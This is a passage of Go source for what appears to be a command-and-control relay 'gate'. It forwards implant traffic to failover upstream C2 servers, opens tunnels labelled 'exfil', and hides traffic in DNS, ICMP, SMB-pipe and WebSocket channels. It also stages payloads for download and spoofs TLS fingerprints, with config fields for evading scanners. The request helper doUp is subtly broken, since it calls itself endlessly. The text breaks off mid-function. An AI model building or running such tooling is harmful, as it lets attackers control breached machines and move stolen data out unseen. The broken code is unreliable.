package main

import (
	"bytes"
	"crypto/aes"
	"crypto/cipher"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/sha1"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"math/big"
	"net"
	"net/http"
	"net/http/httputil"
	"net/url"
	"os"
	"os/exec"
	"os/signal"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"

	"golang.org/x/crypto/acme/autocert"
)

type gateConfig struct {
	SaasHost       string   `json:"saas_host"`
	SaasHosts      []string `json:"saas_hosts"`
	SaasPort       string   `json:"saas_port"`
	ListenPort     string   `json:"listen_port"`
	ShellPort      string   `json:"shell_port"`
	DesktopPort    string   `json:"desktop_port"`
	UpstreamTLS    bool     `json:"upstream_tls"`
	HttpPort       string   `json:"http_port"`
	GateToken      string   `json:"gate_token"`
	Transports     []string `json:"transports"`
	DnsPort        string   `json:"dns_port"`
	SmbPort        string   `json:"smb_port"`
	IcmpEnabled    bool     `json:"icmp_enabled"`
	WsPort         string   `json:"ws_port"`

	NextHop         string   `json:"next_hop,omitempty"`
	NextHopTLS      bool     `json:"next_hop_tls,omitempty"`

	Profile     string `json:"profile,omitempty"`
	ProfileFile string `json:"profile_file,omitempty"`

	AllowCountries []string `json:"allow_countries,omitempty"`
	DenyCountries  []string `json:"deny_countries,omitempty"`
	DenyIPsFile    string   `json:"deny_ips_file,omitempty"`
	BlockPage      string   `json:"block_page,omitempty"`

	JarmMode string `json:"jarm_mode,omitempty"`
	JarmSeed string `json:"jarm_seed,omitempty"`

	BurnDomain    string   `json:"burn_domain,omitempty"`
	BurnVTKey     string   `json:"burn_vt_key,omitempty"`
	BurnAbuseKey  string   `json:"burn_abuse_key,omitempty"`
	BurnBackupPort string  `json:"burn_backup_port,omitempty"`

	Listeners []listenerEntry `json:"listeners,omitempty"`

	RatePerIP      int `json:"rate_per_ip,omitempty"`
	RateGlobal     int `json:"rate_global,omitempty"`
	MaxConnsPerIP  int `json:"max_conns_per_ip,omitempty"`

	GateID  string `json:"gate_id,omitempty"`
	Version string `json:"version,omitempty"`

	PayloadDir       string `json:"payload_dir,omitempty"`
	PayloadTTLHours  int    `json:"payload_ttl_hours,omitempty"`
	PayloadMaxServes int    `json:"payload_max_serves,omitempty"`
}

type listenerEntry struct {
	Proto  string `json:"proto"`
	Port   string `json:"port"`
	Domain string `json:"domain,omitempty"`
}

func decryptConfig() (*gateConfig, error) {
	key, err := hex.DecodeString(_keyHex)
	if err != nil {
		return nil, fmt.Errorf("bad key")
	}
	iv, err := hex.DecodeString(_ivHex)
	if err != nil {
		return nil, fmt.Errorf("bad iv")
	}
	enc, err := hex.DecodeString(_encHex)
	if err != nil {
		return nil, fmt.Errorf("bad data")
	}

	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	if len(enc)%aes.BlockSize != 0 {
		return nil, fmt.Errorf("bad len")
	}
	mode := cipher.NewCBCDecrypter(block, iv)
	mode.CryptBlocks(enc, enc)

	padLen := int(enc[len(enc)-1])
	if padLen > aes.BlockSize || padLen == 0 {
		return nil, fmt.Errorf("bad pad")
	}
	enc = enc[:len(enc)-padLen]

	var cfg gateConfig
	if err := json.Unmarshal(enc, &cfg); err != nil {
		return nil, fmt.Errorf("bad json: %v", err)
	}
	return &cfg, nil
}

func generateSelfSignedCert() (tls.Certificate, error) {
	priv, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		return tls.Certificate{}, err
	}

	serial, _ := rand.Int(rand.Reader, new(big.Int).Lsh(big.NewInt(1), 128))
	tmpl := x509.Certificate{
		SerialNumber: serial,
		Subject:      pkix.Name{Organization: []string{"Internet Services"}},
		NotBefore:    time.Now().Add(-24 * time.Hour),
		NotAfter:     time.Now().Add(10 * 365 * 24 * time.Hour),
		KeyUsage:     x509.KeyUsageKeyEncipherment | x509.KeyUsageDigitalSignature,
		ExtKeyUsage:  []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
	}

	certDER, err := x509.CreateCertificate(rand.Reader, &tmpl, &tmpl, &priv.PublicKey, priv)
	if err != nil {
		return tls.Certificate{}, err
	}

	keyDER, err := x509.MarshalECPrivateKey(priv)
	if err != nil {
		return tls.Certificate{}, err
	}

	certPEM := pemEncode("CERTIFICATE", certDER)
	keyPEM := pemEncode("EC PRIVATE KEY", keyDER)

	return tls.X509KeyPair(certPEM, keyPEM)
}

func pemEncode(blockType string, data []byte) []byte {
	return []byte(fmt.Sprintf("-----BEGIN %s-----\n%s-----END %s-----\n",
		blockType, base64Encode(data), blockType))
}

func base64Encode(data []byte) string {
	const enc = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
	var sb strings.Builder
	for i := 0; i < len(data); i += 3 {
		var n int
		var pad int
		if i+2 < len(data) {
			n = int(data[i])<<16 | int(data[i+1])<<8 | int(data[i+2])
		} else if i+1 < len(data) {
			n = int(data[i])<<16 | int(data[i+1])<<8
			pad = 1
		} else {
			n = int(data[i]) << 16
			pad = 2
		}
		sb.WriteByte(enc[n>>18&0x3f])
		sb.WriteByte(enc[n>>12&0x3f])
		if pad < 2 {
			sb.WriteByte(enc[n>>6&0x3f])
		} else {
			sb.WriteByte('=')
		}
		if pad < 1 {
			sb.WriteByte(enc[n&0x3f])
		} else {
			sb.WriteByte('=')
		}
		if (i/3+1)%19 == 0 {
			sb.WriteByte('\n')
		}
	}
	if sb.Len() > 0 && sb.String()[sb.Len()-1] != '\n' {
		sb.WriteByte('\n')
	}
	return sb.String()
}

var activeConns int64


func saasHTTPClient(cfg *gateConfig) *http.Client {
	return &http.Client{
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		},
		Timeout: 60 * time.Second,
	}
}

func saasBaseURL(cfg *gateConfig) string {
	if cfg.NextHop != "" {
		return chainedBaseURL(cfg)
	}
	scheme := "http"
	if cfg.UpstreamTLS {
		scheme = "https"
	}
	host := activeUpstreamHost(cfg)
	// A failover candidate may carry its own port ("c2.example.net:8443").
	if strings.Contains(host, ":") {
		return fmt.Sprintf("%s://%s", scheme, host)
	}
	// Omit port when it's the default for the scheme to avoid e.g. https://host:443
	if (scheme == "https" && cfg.SaasPort == "443") || (scheme == "http" && cfg.SaasPort == "80") || cfg.SaasPort == "" {
		return fmt.Sprintf("%s://%s", scheme, host)
	}
	return fmt.Sprintf("%s://%s:%s", scheme, host, cfg.SaasPort)
}

// ── Upstream failover ──────────────────────────────────────────────────────
// A gate can be given several upstream C2 addresses. It keeps one active, and
// moves to the next when a call fails. A watchdog probes every candidate and
// clears the mark once a host answers again, so a short outage does not pin the
// gate to a standby for good.

var (
	upMu       sync.Mutex
	upActive   string
	upBadUntil = map[string]time.Time{}
)

func upstreamHosts(cfg *gateConfig) []string {
	if len(cfg.SaasHosts) > 0 {
		out := make([]string, 0, len(cfg.SaasHosts))
		for _, h := range cfg.SaasHosts {
			if strings.TrimSpace(h) != "" {
				out = append(out, strings.TrimSpace(h))
			}
		}
		if len(out) > 0 {
			return out
		}
	}
	if cfg.SaasHost != "" {
		return []string{cfg.SaasHost}
	}
	return nil
}

func activeUpstreamHost(cfg *gateConfig) string {
	hosts := upstreamHosts(cfg)
	if len(hosts) == 0 {
		return cfg.SaasHost
	}
	upMu.Lock()
	defer upMu.Unlock()
	if upActive != "" {
		for _, h := range hosts {
			if h == upActive && time.Now().After(upBadUntil[h]) {
				return h
			}
		}
	}
	for _, h := range hosts {
		if time.Now().After(upBadUntil[h]) {
			upActive = h
			return h
		}
	}
	upActive = hosts[0]
	return hosts[0]
}

func upstreamFailed(cfg *gateConfig, why string) {
	hosts := upstreamHosts(cfg)
	if len(hosts) < 2 {
		return
	}
	upMu.Lock()
	host := upActive
	if host == "" {
		host = hosts[0]
	}
	upBadUntil[host] = time.Now().Add(60 * time.Second)
	next := hosts[0]
	for _, h := range hosts {
		if h != host && time.Now().After(upBadUntil[h]) {
			next = h
			break
		}
	}
	upActive = next
	upMu.Unlock()
	fmt.Fprintf(os.Stderr, "[gate] upstream %s failed (%s), now using %s\n", host, why, next)
}

func upstreamBaseURL(cfg *gateConfig, port string) string {
	scheme := "http"
	if cfg.UpstreamTLS {
		scheme = "https"
	}
	host := activeUpstreamHost(cfg)
	// A candidate may already carry its own port ("c2.example.net:8443").
	if strings.Contains(host, ":") {
		return fmt.Sprintf("%s://%s", scheme, host)
	}
	if port == "" {
		return fmt.Sprintf("%s://%s", scheme, host)
	}
	if (scheme == "https" && port == "443") || (scheme == "http" && port == "80") {
		return fmt.Sprintf("%s://%s", scheme, host)
	}
	return fmt.Sprintf("%s://%s:%s", scheme, host, port)
}

// doUp runs one upstream call and marks the host bad when the network fails.
func doUp(cfg *gateConfig, client *http.Client, req *http.Request) (*http.Response, error) {
	resp, err := doUp(cfg, client, req)
	if err != nil {
		upstreamFailed(cfg, err.Error())
	}
	return resp, err
}

func startUpstreamWatch(cfg *gateConfig) {
	hosts := upstreamHosts(cfg)
	if len(hosts) < 2 {
		return
	}
	go func() {
		for {
			time.Sleep(30 * time.Second)
			best := -1
			for i, h := range hosts {
				probe := *cfg
				probe.SaasHost = h
				probe.SaasHosts = []string{h}
				port := cfg.SaasPort
				client := &http.Client{
					Transport: &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}},
					Timeout:   5 * time.Second,
				}
				resp, err := client.Get(upstreamBaseURL(&probe, port) + "/healthz")
				if err == nil && resp != nil {
					io.Copy(io.Discard, resp.Body)
					resp.Body.Close()
					if resp.StatusCode < 500 {
						upMu.Lock()
						delete(upBadUntil, h)
						upMu.Unlock()
						if best == -1 {
							best = i
						}
					}
				}
			}
			// Prefer the earliest healthy candidate: when the primary comes
			// back, the gate returns to it instead of staying on the standby.
			if best >= 0 {
				upMu.Lock()
				cur := -1
				for i, h := range hosts {
					if h == upActive {
						cur = i
						break
					}
				}
				if cur == -1 || best < cur {
					upActive = hosts[best]
				}
				upMu.Unlock()
			}
		}
	}()
}

func handleTCPTunnel(clientConn net.Conn, cfg *gateConfig, connType string) {
	remoteAddr := clientConn.RemoteAddr().String()
	if isIPBlocked(remoteAddr) || !rateAllow(remoteAddr) {
		clientConn.Close()
		return
	}
	atomic.AddInt64(&activeConns, 1)
	atomic.AddInt64(&totalConns, 1)
	rateTrackConn(remoteAddr, 1)
	defer func() {
		atomic.AddInt64(&activeConns, -1)
		rateTrackConn(remoteAddr, -1)
	}()
	defer clientConn.Close()

	client := saasHTTPClient(cfg)
	base := saasBaseURL(cfg)

	bodyJSON, _ := json.Marshal(map[string]string{"type": connType})
	openReq, _ := http.NewRequest("POST", base+"/api/gate/tcp/open",
		strings.NewReader(string(bodyJSON)))
	if openReq == nil {
		return
	}
	openReq.Header.Set("X-Gate-Token", cfg.GateToken)
	openReq.Header.Set("Content-Type", "application/json")

	resp, err := doUp(cfg, client, openReq)
	if err != nil {
		fmt.Fprintf(os.Stderr, "[gate] tcp tunnel open failed: %v\n", err)
		return
	}
	respData, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if resp.StatusCode != 200 {
		fmt.Fprintf(os.Stderr, "[gate] tcp tunnel open rejected: %d\n", resp.StatusCode)
		return
	}

	var openResp struct {
		TunnelID string `json:"tunnel_id"`
	}
	if json.Unmarshal(respData, &openResp) != nil || openResp.TunnelID == "" {
		return
	}
	tunnelID := openResp.TunnelID
	fmt.Printf("[gate] tcp tunnel opened: %s (%s)\n", tunnelID, connType)

	done := make(chan struct{})

	// Goroutine 1: read from client TCP, POST to SaaS
	go func() {
		defer func() {
			select {
			case <-done:
			default:
				close(done)
			}
		}()
		buf := make([]byte, 65536)
		for {
			clientConn.SetReadDeadline(time.Now().Add(3600 * time.Second))
			n, err := clientConn.Read(buf)
			if n > 0 {
				sendReq, _ := http.NewRequest("POST",
					base+"/api/gate/tcp/send/"+tunnelID,
					strings.NewReader(string(buf[:n])))
				if sendReq != nil {
					sendReq.Header.Set("X-Gate-Token", cfg.GateToken)
					r, e := doUp(cfg, client, sendReq)
					if e != nil || (r != nil && r.StatusCode == 410) {
						if r != nil {
							r.Body.Close()
						}
						return
					}
					if r != nil {
						r.Body.Close()
					}
				}
			}
			if err != nil {
				return
			}
		}
	}()

	// Goroutine 2: long-poll SaaS for downstream data, write to client TCP
	go func() {
		defer func() {
			select {
			case <-done:
			default:
				close(done)
			}
		}()
		recvClient := &http.Client{
			Transport: &http.Transport{
				TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
			},
			Timeout: 35 * time.Second,
		}
		for {
			recvReq, _ := http.NewRequest("GET",
				base+"/api/gate/tcp/recv/"+tunnelID, nil)
			if recvReq == nil {
				return
			}
			recvReq.Header.Set("X-Gate-Token", cfg.GateToken)
			r, e := doUp(cfg, recvClient, recvReq)
			if e != nil {
				select {
				case <-done:
					return
				default:
					time.Sleep(time.Second)
					continue
				}
			}
			if r.StatusCode == 410 {
				r.Body.Close()
				return
			}
			data, _ := io.ReadAll(r.Body)
			r.Body.Close()
			if len(data) > 0 {
				clientConn.SetWriteDeadline(time.Now().Add(30 * time.Second))
				_, err := clientConn.Write(data)
				if err != nil {
					return
				}
			}
		}
	}()

	<-done

	// Close tunnel on SaaS
	closeReq, _ := http.NewRequest("DELETE",
		base+"/api/gate/tcp/close/"+tunnelID, nil)
	if closeReq != nil {
		closeReq.Header.Set("X-Gate-Token", cfg.GateToken)
		r, e := doUp(cfg, client, closeReq)
		if e == nil && r != nil {
			r.Body.Close()
		}
	}
	fmt.Printf("[gate] tcp tunnel closed: %s\n", tunnelID)
}

func handleTCPConnection(clientConn net.Conn, cfg *gateConfig) {
	handleTCPTunnel(clientConn, cfg, "exfil")
}

func startHTTPProxy(cfg *gateConfig, cert tls.Certificate) {
	backendURL, err := url.Parse(saasBaseURL(cfg))
	if err != nil {
		fmt.Fprintf(os.Stderr, "[gate] http proxy: bad backend URL: %v\n", err)
		return
	}

	fmt.Printf("[gate] HTTPS proxy backend: %s\n", backendURL.String())

	proxy := httputil.NewSingleHostReverseProxy(backendURL)
	// The upstream can change while the gate runs, so the target is read per
	// request instead of being fixed at start.
	proxy.Director = func(r *http.Request) {
		target, err := url.Parse(saasBaseURL(cfg))
		if err != nil {
			return
		}
		r.URL.Scheme = target.Scheme
		r.URL.Host = target.Host
		r.Host = target.Host
	}
	proxy.Transport = &http.Transport{
		TLSClientConfig:   &tls.Config{InsecureSkipVerify: true},
		MaxIdleConns:       20,
		IdleConnTimeout:    30 * time.Second,
		DisableCompression: true,
	}

	proxy.ErrorHandler = func(w http.ResponseWriter, r *http.Request, err error) {
		fmt.Fprintf(os.Stderr, "[gate] proxy error %s %s: %v\n", r.Method, r.URL.Path, err)
		// Move to the next upstream so the following request can succeed.
		upstreamFailed(cfg, err.Error())
		w.WriteHeader(http.StatusBadGateway)
	}

	origDirector := proxy.Director
	proxy.Director = func(req *http.Request) {
		origDirector(req)
		req.Header.Set("X-Gate-Token", cfg.GateToken)
		req.Header.Set("X-Forwarded-Host", req.Host)
		req.Header.Set("X-Forwarded-Proto", "https")
		req.Host = backendURL.Host
	}

	handler := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if isIPBlocked(r.RemoteAddr) {
			w.Header().Set("Content-Type", "text/html")
			w.WriteHeader(404)
			w.Write([]byte(geoBlockPage))
			return
		}
		if r.Header.Get("X-Grevikt-Build") == "" && !rateAllow(r.RemoteAddr) {
			w.WriteHeader(429)
			return
		}
		atomic.AddInt64(&totalConns, 1)

		if strings.HasPrefix(r.URL.Path, "/gate/payload/") {
				sub := strings.TrimPrefix(r.URL.Path, "/gate/payload/")
				if sub == "upload" && (r.Method == "POST" || r.Method == "PUT") {
					if r.Header.Get("X-Gate-Token") != cfg.GateToken {
						http.Error(w, "forbidden", 403)
					} else {
						gatePayloadUpload(w, r, cfg)
					}
				} else if r.Method == "DELETE" {
					if r.Header.Get("X-Gate-Token") != cfg.GateToken {
						http.Error(w, "forbidden", 403)
					} else {
						gatePayloadDelete(w, r, sub)
					}
				} else {
					gatePayloadGet(w, r, sub, cfg)
				}
				return
			}

			if strings.HasPrefix(r.URL.Path, "/payload/") {
			if r.Method == "PUT" || r.Method == "POST" {
				if r.Header.Get("X-Gate-Token") == cfg.GateToken {
					payloadPut(w, r)
				} else {
					http.NotFound(w, r)
				}
			} else {
				payloadGet(w, r)
			}
			return
		}

		fmt.Printf("[gate] %s %s %s from %s\n", r.Method, r.URL.Path, r.Proto, r.RemoteAddr)
		if strings.Contains(r.URL.Path, "/socks/") &&
			strings.HasPrefix(r.URL.Path, "/api/sessions/") {
			socksHandleAPI(w, r, cfg)
			return
		}
		profileUnwrap(r)
		malleableRewrite(r)
		proxy.ServeHTTP(w, r)
	})

	tlsCfg := &tls.Config{
		Certificates: []tls.Certificate{cert},
		MinVersion:   tls.VersionTLS12,
	}
	applyJARM(tlsCfg, cfg)
	if acmeManager != nil {
		tlsCfg.GetCertificate = acmeManager.GetCertificate
		tlsCfg.Certificates = nil
	}

	srv := &http.Server{
		Addr:      ":" + cfg.HttpPort,
		Handler:   handler,
		TLSConfig: tlsCfg,
	}

	if acmeManager == nil {
		go func() {
			http.ListenAndServe(":80", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				target := "https://" + r.Host + r.URL.RequestURI()
				http.Redirect(w, r, target, http.StatusMovedPermanently)
			}))
		}()
	}

	if err := srv.ListenAndServeTLS("", ""); err != nil {
		fmt.Fprintf(os.Stderr, "[gate] http proxy listen failed: %v\n", err)
	}
}

func startSMBListener(cfg *gateConfig, cert tls.Certificate) {
	if cfg.SmbPort == "" || cfg.SmbPort == "0" {
		return
	}

	listener, err := net.Listen("tcp", ":"+cfg.SmbPort)
	if err != nil {
		fmt.Fprintf(os.Stderr, "smb listen failed: %v\n", err)
		return
	}
	fmt.Printf("[gate] SMB pipe listener on :%s\n", cfg.SmbPort)

	for {
		conn, err := listener.Accept()
		if err != nil {
			break
		}
		go handleSMBClient(conn, cfg)
	}
}

func handleSMBClient(clientConn net.Conn, cfg *gateConfig) {
	defer clientConn.Close()

	httpPort := cfg.HttpPort
	if httpPort == "" || httpPort == "0" {
		httpPort = cfg.SaasPort
	}
	baseURL := upstreamBaseURL(cfg, httpPort)

	tr := &http.Transport{
		TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
	}
	client := &http.Client{Transport: tr, Timeout: 30 * time.Second}

	for {
		clientConn.SetReadDeadline(time.Now().Add(30 * time.Second))
		lenHdr := make([]byte, 4)
		if _, err := io.ReadFull(clientConn, lenHdr); err != nil {
			return
		}
		msgLen := binary.BigEndian.Uint32(lenHdr)
		if msgLen == 0 || msgLen > 10*1024*1024 {
			return
		}

		data := make([]byte, msgLen)
		if _, err := io.ReadFull(clientConn, data); err != nil {
			return
		}

		text := string(data)
		parts := strings.SplitN(text, "\n", 3)
		path := "/"
		hdrsStr := ""
		body := ""
		if len(parts) >= 1 {
			path = parts[0]
		}
		if len(parts) >= 2 {
			hdrsStr = parts[1]
		}
		if len(parts) >= 3 {
			body = parts[2]
		}

		var req *http.Request
		if body != "" {
			req, _ = http.NewRequest("POST", baseURL+path, strings.NewReader(body))
		} else {
			req, _ = http.NewRequest("GET", baseURL+path, nil)
		}
		if req == nil {
			continue
		}

		req.Header.Set("X-Gate-Token", cfg.GateToken)
		if hdrsStr != "" {
			for _, line := range strings.Split(hdrsStr, "\r\n") {
				if idx := strings.Index(line, ":"); idx > 0 {
					req.Header.Set(strings.TrimSpace(line[:idx]), strings.TrimSpace(line[idx+1:]))
				}
			}
		}

		resp, err := doUp(cfg, client, req)
		var respData []byte
		if err == nil {
			respData, _ = io.ReadAll(resp.Body)
			resp.Body.Close()
		}

		respHdr := make([]byte, 4)
		binary.BigEndian.PutUint32(respHdr, uint32(len(respData)))
		clientConn.Write(respHdr)
		clientConn.Write(respData)
	}
}

func startDNSListener(cfg *gateConfig) {
	if cfg.DnsPort == "" || cfg.DnsPort == "0" {
		return
	}

	addr, err := net.ResolveUDPAddr("udp", ":"+cfg.DnsPort)
	if err != nil {
		fmt.Fprintf(os.Stderr, "dns resolve failed: %v\n", err)
		return
	}
	conn, err := net.ListenUDP("udp", addr)
	if err != nil {
		fmt.Fprintf(os.Stderr, "dns listen failed: %v\n", err)
		return
	}
	defer conn.Close()
	fmt.Printf("[gate] DNS listener on :%s\n", cfg.DnsPort)

	buf := make([]byte, 65535)
	for {
		n, remoteAddr, err := conn.ReadFromUDP(buf)
		if err != nil {
			continue
		}
		pkt := make([]byte, n)
		copy(pkt, buf[:n])
		go handleDNSPacket(pkt, remoteAddr, conn, cfg)
	}
}

func handleDNSPacket(pkt []byte, addr *net.UDPAddr, conn *net.UDPConn, cfg *gateConfig) {
	if len(pkt) < 12 {
		return
	}
	txid := pkt[:2]

	pos := 12
	var labels []string
	for pos < len(pkt) && pkt[pos] != 0 {
		llen := int(pkt[pos])
		pos++
		if pos+llen > len(pkt) {
			return
		}
		labels = append(labels, string(pkt[pos:pos+llen]))
		pos += llen
	}
	pos++
	if pos+4 > len(pkt) {
		return
	}
	qtype := binary.BigEndian.Uint16(pkt[pos : pos+2])
	if qtype != 16 {
		return
	}

	qname := strings.Join(labels, ".")

	httpPort := cfg.HttpPort
	if httpPort == "" || httpPort == "0" {
		httpPort = cfg.SaasPort
	}

	tr := &http.Transport{
		TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
	}
	client := &http.Client{Transport: tr, Timeout: 10 * time.Second}

	reqURL := upstreamBaseURL(cfg, httpPort) + "/api/gate/dns"
	bodyJSON, _ := json.Marshal(map[string]interface{}{
		"qname": qname,
		"txid":  fmt.Sprintf("%02x%02x", txid[0], txid[1]),
	})
	req, _ := http.NewRequest("POST", reqURL, strings.NewReader(string(bodyJSON)))
	if req == nil {
		return
	}
	req.Header.Set("X-Gate-Token", cfg.GateToken)
	req.Header.Set("Content-Type", "application/json")

	resp, err := doUp(cfg, client, req)
	if err != nil {
		return
	}
	defer resp.Body.Close()
	respData, _ := io.ReadAll(resp.Body)

	if len(respData) > 0 {
		conn.WriteToUDP(respData, addr)
	}
}

func startICMPListener(cfg *gateConfig) {
	if !cfg.IcmpEnabled {
		return
	}

	conn, err := net.ListenPacket("ip4:icmp", "0.0.0.0")
	if err != nil {
		fmt.Fprintf(os.Stderr, "icmp listen failed (need root): %v\n", err)
		return
	}
	defer conn.Close()
	fmt.Printf("[gate] ICMP listener active\n")

	buf := make([]byte, 65535)
	for {
		n, addr, err := conn.ReadFrom(buf)
		if err != nil {
			continue
		}
		pkt := make([]byte, n)
		copy(pkt, buf[:n])
		go handleICMPPacket(pkt, addr, conn, cfg)
	}
}

func handleICMPPacket(pkt []byte, addr net.Addr, conn net.PacketConn, cfg *gateConfig) {
	if len(pkt) < 12 {
		return
	}
	if pkt[0] != 8 {
		return
	}

	icmpID := binary.BigEndian.Uint16(pkt[4:6])
	icmpSeq := binary.BigEndian.Uint16(pkt[6:8])
	payload := pkt[8:]

	if len(payload) < 4 {
		return
	}
	magic := binary.BigEndian.Uint32(payload[:4])
	if magic != 0x47525654 {
		return
	}

	data := payload[4:]
	text := string(data)
	parts := strings.SplitN(text, "\n", 3)
	path := "/"
	hdrsStr := ""
	body := ""
	if len(parts) >= 1 {
		path = parts[0]
	}
	if len(parts) >= 2 {
		hdrsStr = parts[1]
	}
	if len(parts) >= 3 {
		body = parts[2]
	}

	httpPort := cfg.HttpPort
	if httpPort == "" || httpPort == "0" {
		httpPort = cfg.SaasPort
	}
	baseURL := upstreamBaseURL(cfg, httpPort)

	tr := &http.Transport{
		TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
	}
	client := &http.Client{Transport: tr, Timeout: 10 * time.Second}

	var req *http.Request
	if body != "" {
		req, _ = http.NewRequest("POST", baseURL+path, strings.NewReader(body))
	} else {
		req, _ = http.NewRequest("GET", baseURL+path, nil)
	}
	if req == nil {
		return
	}

	req.Header.Set("X-Gate-Token", cfg.GateToken)
	if hdrsStr != "" {
		for _, line := range strings.Split(hdrsStr, "\r\n") {
			if idx := strings.Index(line, ":"); idx > 0 {
				req.Header.Set(strings.TrimSpace(line[:idx]), strings.TrimSpace(line[idx+1:]))
			}
		}
	}

	resp, err := doUp(cfg, client, req)
	var respData []byte
	if err == nil {
		respData, _ = io.ReadAll(resp.Body)
		resp.Body.Close()
	}

	replyPayload := make([]byte, 4+len(respData))
	binary.BigEndian.PutUint32(replyPayload[:4], 0x47525654)
	copy(replyPayload[4:], respData)

	reply := make([]byte, 8+len(replyPayload))
	reply[0] = 0
	reply[1] = 0
	binary.BigEndian.PutUint16(reply[4:6], icmpID)
	binary.BigEndian.PutUint16(reply[6:8], icmpSeq)
	copy(reply[8:], replyPayload)

	cksum := icmpChecksum(reply)
	binary.BigEndian.PutUint16(reply[2:4], cksum)

	conn.WriteTo(reply, addr)
}

func icmpChecksum(data []byte) uint16 {
	var sum uint32
	length := len(data)
	for i := 0; i+1 < length; i += 2 {
		sum += uint32(binary.BigEndian.Uint16(data[i : i+2]))
	}
	if length%2 == 1 {
		sum += uint32(data[length-1]) << 8
	}
	sum = (sum >> 16) + (sum & 0xffff)
	sum += sum >> 16
	return ^uint16(sum)
}

func startWSListener(cfg *gateConfig) {
	if cfg.WsPort == "" || cfg.WsPort == "0" {
		return
	}

	listener, err := net.Listen("tcp", ":"+cfg.WsPort)
	if err != nil {
		fmt.Fprintf(os.Stderr, "ws listen failed: %v\n", err)
		return
	}
	fmt.Printf("[gate] WebSocket listener on :%s\n", cfg.WsPort)

	mux := http.NewServeMux()
	mux.HandleFunc("/ws", func(w http.ResponseWriter, r *http.Request) {
		if !strings.EqualFold(r.Header.Get("Upgrade"), "websocket") {
			w.WriteHeader(http.StatusBadRequest)
			return
		}
		wsKey := r.Header.Get("Sec-WebSocket-Key")
		if wsKey == "" {
			w.WriteHeader(http.StatusBadRequest)
			return
		}

		h := sha1.New()
		h.Write([]byte(wsKey + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11"))
		acceptKey := base64.StdEncoding.EncodeToString(h.Sum(nil))

		hj, ok := w.(http.Hijacker)
		if !ok {
			w.WriteHeader(http.StatusInternalServerError)
			return
		}
		conn, bufrw, err := hj.Hijack()
		if err != nil {
			return
		}

		bufrw.WriteString("HTTP/1.1 101 Switching Protocols\r\n")
		bufrw.WriteString("Upgrade: websocket\r\n")
		bufrw.WriteString("Connection: Upgrade\r\n")
		bufrw.WriteString("Sec-WebSocket-Accept: " + acceptKey + "\r\n\r\n")
		bufrw.Flush()

		go handleWSConn(conn, cfg)
	})

	srv := &http.Server{Handler: mux}
	if err := srv.Serve(listener); err != nil {
		fmt.Fprintf(os.Stderr, "ws serve failed: %v\n", err)
	}
}

func handleWSConn(conn net.Conn, cfg *gateConfig) {
	defer conn.Close()

	httpPort := cfg.HttpPort
	if httpPort == "" || httpPort == "0" {
		httpPort = cfg.SaasPort
	}
	baseURL := upstreamBaseURL(cfg, httpPort)

	tr := &http.Transport{
		TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
	}
	client := &http.Client{Transport: tr, Timeout: 30 * time.Second}

	for {
		conn.SetReadDeadline(time.Now().Add(60 * time.Second))
		data, err := wsReadFrame(conn)
		if err != nil {
			return
		}

		text := string(data)
		parts := strings.SplitN(text, "\n", 3)
		path := "/"
		hdrsStr := ""
		body := ""
		if len(parts) >= 1 {
			path = parts[0]
		}
		if len(parts) >= 2 {
			hdrsStr = parts[1]
		}
		if len(parts) >= 3 {
			body = parts[2]
		}

		var req *http.Request
		if body != "" {
			req, _ = http.NewRequest("POST", baseURL+path, strings.NewReader(body))
		} else {
			req, _ = http.NewRequest("GET", baseURL+path, nil)
		}
		if req == nil {
			continue
		}

		req.Header.Set("X-Gate-Token", cfg.GateToken)
		if hdrsStr != "" {
			for _, line := range strings.Split(hdrsStr, "\r\n") {
				if idx := strings.Index(line, ":"); idx > 0 {
					req.Header.Set(strings.TrimSpace(line[:idx]), strings.TrimSpace(line[idx+1:]))
				}
			}
		}

		resp, err := doUp(cfg, client, req)
		var respData []byte
		if err == nil {
			respData, _ = io.ReadAll(resp.Body)
			resp.Body.Close()
		}

		wsWriteFrame(conn, respData)
	}
}

func wsReadFrame(conn net.Conn) ([]byte, error) {
	hdr := make([]byte, 2)
	if _, err := io.ReadFull(conn, hdr); err != nil {
		return nil, err
	}

	if hdr[0]&0x08 != 0 {
		return nil, fmt.Errorf("close frame")
	}

	payloadLen := int(hdr[1] & 0x7f)
	masked := hdr[1]&0x80 != 0

	if payloadLen == 126 {
		ext := make([]byte, 2)
		if _, err := io.ReadFull(conn, ext); err != nil {
			return nil, err
		}
		payloadLen = int(binary.BigEndian.Uint16(ext))
	} else if payloadLen == 127 {
		ext := make([]byte, 8)
		if _, err := io.ReadFull(conn, ext); err != nil {
			return nil, err
		}
		payloadLen = int(binary.BigEndian.Uint64(ext))
	}

	if payloadLen > 10*1024*1024 {
		return nil, fmt.Errorf("frame too large")
	}

	var maskKey [4]byte
	if masked {
		if _, err := io.ReadFull(conn, maskKey[:]); err != nil {
			return nil, err
		}
	}

	data := make([]byte, payloadLen)
	if _, err := io.ReadFull(conn, data); err != nil {
		return nil, err
	}

	if masked {
		for i := range data {
			data[i] ^= maskKey[i%4]
		}
	}

	return data, nil
}

func wsWriteFrame(conn net.Conn, data []byte) error {
	var hdr []byte
	l := len(data)
	if l < 126 {
		hdr = []byte{0x82, byte(l)}
	} else if l < 65536 {
		hdr = []byte{0x82, 126, byte(l >> 8), byte(l & 0xff)}
	} else {
		hdr = make([]byte, 10)
